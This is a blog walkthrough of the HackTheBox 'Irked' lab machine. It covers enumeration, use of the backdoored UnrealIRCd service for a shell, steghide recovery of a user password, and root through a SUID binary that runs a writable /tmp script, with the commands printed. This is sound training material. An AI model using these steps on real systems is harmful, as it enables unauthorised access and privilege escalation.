---
title: "Hackthebox Irked Walkthrough"
description: "Hackthebox Irked Walkthrough"
date: 2026-12-26 21:08:42 +0530
categories: [Walkthrough]
tags: [hackthebox,Irked,Walkthrough,Linux]
image :
    path : /assets/img/irked/banner.png
---

- Irked is a Linux Easy Level Machine . we get a foothold through a backdoored `UnrealIRCd` , recover a steghide password hidden in a web image to become a user , and then abuse a SUID binary that calls an attacker controlled script for root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- First we start with the nmap scan

```
â”Œâ”€â”€(kaliã‰¿kali)-[~]
â””â”€$ nmap -sC -sV -p- 10.10.10.117 --min-rate=4000
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 6.7p1 Debian
80/tcp    open  http    Apache httpd 2.4.10 ((Debian))
111/tcp   open  rpcbind
6697/tcp  open  irc     UnrealIRCd
8067/tcp  open  irc     UnrealIRCd
65534/tcp open  irc     UnrealIRCd
Service Info: Host: irked.htb
```

![](/assets/img/irked/20250630201809.png)

![](/assets/img/irked/20250630201819.png)

- the web page is just a picture saying "IRC is almost working!" , and the IRC service is `UnrealIRCd` running on a few ports . that version of UnrealIRCd is famous for shipping with a backdoor (`CVE-2010-2075`) that executes any command sent after a special `AB;` token .

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- i use the UnrealIRCd backdoor to run a reverse shell command against the service , and catch a shell as the `ircd` user .

![](/assets/img/irked/20250630202415.png)

![](/assets/img/irked/20250630202924.png)

![](/assets/img/irked/20250630203410.png)

![](/assets/img/irked/20250630203437.png)

![](/assets/img/irked/20250630203946.png)

- i upgrade the shell to a tty , and to make life easier i drop my own SSH key into `ircd`'s authorized_keys so i can log in cleanly over SSH .

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

![](/assets/img/irked/20250630204042.png)

![](/assets/img/irked/20250630204738.png)

## <span style="color: DarkSalmon;"><b># Lateral Movement â€” steghide</b></span>
-----

- as `ircd` i look in the other user's home directory and find `/home/djmardov/Documents/.backup` , which mentions a "steg backup pw" .

```
ircd@irked:/home/djmardov/Documents$ cat .backup
Super elite steg backup pw
UPupDOWNdownLRlrBAbaSSss
```

- that password is clearly meant for steghide . i download the image from the web server (`irked.jpg`) and extract the hidden data using that passphrase , which gives me djmardov's password .

```
â””â”€$ steghide extract -sf irked.jpg 
Enter passphrase: 
wrote extracted data to "pass.txt".
â””â”€$ cat pass.txt      
Kab6h+m+bbp2J:HG
```

- now i SSH in as `djmardov` and grab the user flag .

```
â””â”€$ ssh djmardov@10.10.10.117     
djmardov@irked:~$ cat user.txt
048743a2b143c779e6713ba62eb5ee96
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- i look for SUID binaries and find an unusual one , `/usr/bin/viewuser` . running it shows that it tries to execute `/tmp/listusers` , which does not exist .

```
djmardov@irked:/$ /usr/bin/viewuser
This application is being devleoped to set and test user permissions
...
sh: 1: /tmp/listusers: not found
```

- since `viewuser` is SUID root and it blindly runs `/tmp/listusers` , i just create that file with a shell inside it , make it executable , and run `viewuser` again .

```
djmardov@irked:/$ echo '/bin/sh' > /tmp/listusers
djmardov@irked:/$ chmod 777 /tmp/listusers 
djmardov@irked:/$ /usr/bin/viewuser
# whoami
root
# cat /root/root.txt
23ff36e452213d73afc71f189c6d50a0
```

- and that's Irked owned . the UnrealIRCd backdoor is a well known easy foothold , the steghide step is a fun little detour , and the SUID binary calling a world-writable script is a textbook privilege escalation .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, Iâ€™d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
